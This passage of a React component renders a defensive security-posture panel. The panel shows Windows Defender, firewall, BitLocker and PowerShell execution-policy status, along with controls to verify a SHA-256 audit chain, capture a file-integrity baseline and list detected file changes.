                  Live Defender, Firewall, BitLocker, ExecutionPolicy, and SHA-256 FIM/Audit verification.
                </p>
              </div>
              <button
                type="button"
                onClick={loadAll}
                className="inline-flex items-center gap-1 px-2 py-1 text-[11px] tui-pane border border-[#CBD2D9] dark:border-[#263038] bg-white dark:bg-[#0D1115]"
              >
                <RefreshCw className={`w-3 h-3 ${loading ? 'animate-spin' : ''}`} />
                <span>Re-Scan</span>
              </button>
            </div>

            <div className="p-4 space-y-3 text-xs">
              {posture && (
                <div className="grid grid-cols-1 sm:grid-cols-2 gap-2.5 text-[11px]">
                  <div className="p-2.5 tui-pane border border-[#CBD2D9] dark:border-[#263038] bg-[#F8FAFC] dark:bg-[#0D1115]">
                    <span className="text-[#64748B] dark:text-[#8B98A5] block">
                      Windows Defender Antivirus
                    </span>
                    <strong
                      className={
                        posture.defenderRealtimeProtection ? 'text-[#3FB950]' : 'text-[#F85149]'
                      }
                    >
                      {posture.defenderRealtimeProtection
                        ? 'Enabled (Real-Time Active)'
                        : 'Disabled / Attention'}
                    </strong>
                  </div>

                  <div className="p-2.5 tui-pane border border-[#CBD2D9] dark:border-[#263038] bg-[#F8FAFC] dark:bg-[#0D1115]">
                    <span className="text-[#64748B] dark:text-[#8B98A5] block">
                      Windows Firewall Profiles
                    </span>
                    <strong className="text-[#3FB950]">
                      Dom:{posture.firewallDomainEnabled ? 'ON' : 'OFF'} · Priv:
                      {posture.firewallPrivateEnabled ? 'ON' : 'OFF'} · Pub:
                      {posture.firewallPublicEnabled ? 'ON' : 'OFF'}
                    </strong>
                  </div>

                  <div className="p-2.5 tui-pane border border-[#CBD2D9] dark:border-[#263038] bg-[#F8FAFC] dark:bg-[#0D1115]">
                    <span className="text-[#64748B] dark:text-[#8B98A5] block">
                      Workspace Drive BitLocker
                    </span>
                    <strong className="text-[#111820] dark:text-[#E6EDF3]">
                      {posture.bitLockerWorkspaceStatus}
                    </strong>
                  </div>

                  <div className="p-2.5 tui-pane border border-[#CBD2D9] dark:border-[#263038] bg-[#F8FAFC] dark:bg-[#0D1115]">
                    <span className="text-[#64748B] dark:text-[#8B98A5] block">
                      PowerShell ExecutionPolicy
                    </span>
                    <strong className="text-[#58A6FF]">{posture.powerShellExecutionPolicy}</strong>
                  </div>
                </div>
              )}

              {/* FIM & Audit Ledger Verification Controls */}
              <div className="pt-2 border-t border-[#CBD2D9] dark:border-[#263038] flex flex-wrap items-center justify-between gap-2">
                <div className="text-[11px] text-[#475569] dark:text-[#8B98A5]">
                  FIM Baseline:{' '}
                  {fim?.baselineCapturedAt
                    ? `${new Date(fim.baselineCapturedAt).toLocaleTimeString()} (${fim.trackedFilesCount} files)`
                    : 'Not captured'}
                </div>
                <div className="flex flex-wrap items-center gap-1.5">
                  <button
                    type="button"
                    onClick={handleVerifyFimAndAudit}
                    className="inline-flex items-center gap-1 px-2.5 py-1 text-[11px] font-semibold tui-pane border border-[#58A6FF] text-[#1D4ED8] dark:text-[#58A6FF]"
                  >
                    <ShieldAlert className="w-3 h-3" />
                    <span>Verify SHA-256 Chain &amp; FIM</span>
                  </button>
                  <button
                    type="button"
                    onClick={handleCaptureFimBaseline}
                    className="inline-flex items-center gap-1 px-2.5 py-1 text-[11px] font-semibold tui-pane border border-[#3FB950] text-[#1E6F3C] dark:text-[#3FB950]"
                  >
                    <FileCheck className="w-3 h-3" />
                    <span>Capture New FIM Baseline</span>
                  </button>
                </div>
              </div>

              {fim && !fim.clean && fim.anomalies.length > 0 && (
                <div className="p-2.5 tui-pane border border-[#D29922] bg-[#FFFBEB] dark:bg-[#231B0B] text-[11px] space-y-1">
                  <div className="font-bold text-[#B45309] dark:text-[#D29922] flex items-center gap-1.5">
                    <AlertTriangle className="w-3.5 h-3.5" />
                    <span>
                      Workspace File Integrity Changes Detected ({fim.anomalies.length}):
                    </span>
                  </div>
                  <ul className="space-y-0.5 text-[#111820] dark:text-[#E6EDF3] max-h-28 overflow-auto">
                    {fim.anomalies.map((a) => (
                      <li key={a.relativePath}>
                        [{a.status.toUpperCase()}] {mPath(a.relativePath)}{' '}
                        {a.actualHash ? `(sha256: ${a.actualHash}...)` : ''}
                      </li>
                    ))}
                  </ul>
                </div>
              )}

              {posture && posture.recommendations.length > 0 && (
                <div className="text-[11px] text-[#475569] dark:text-[#8B98A5] space-y-1 pt-1">
                  <span className="font-semibold text-[#111820] dark:text-[#E6EDF3] block">
                    Zero-Trust Recommendations:
                  </span>
                  <ul className="list-disc list-inside space-y-0.5">
                    {posture.recommendations.map((rec, idx) => (
                      <li key={idx}>{rec}</li>
                    ))}
                  </ul>
                </div>
              )}
            </div>
          </section>
        </div>
      </div>
    </div>
  );
}
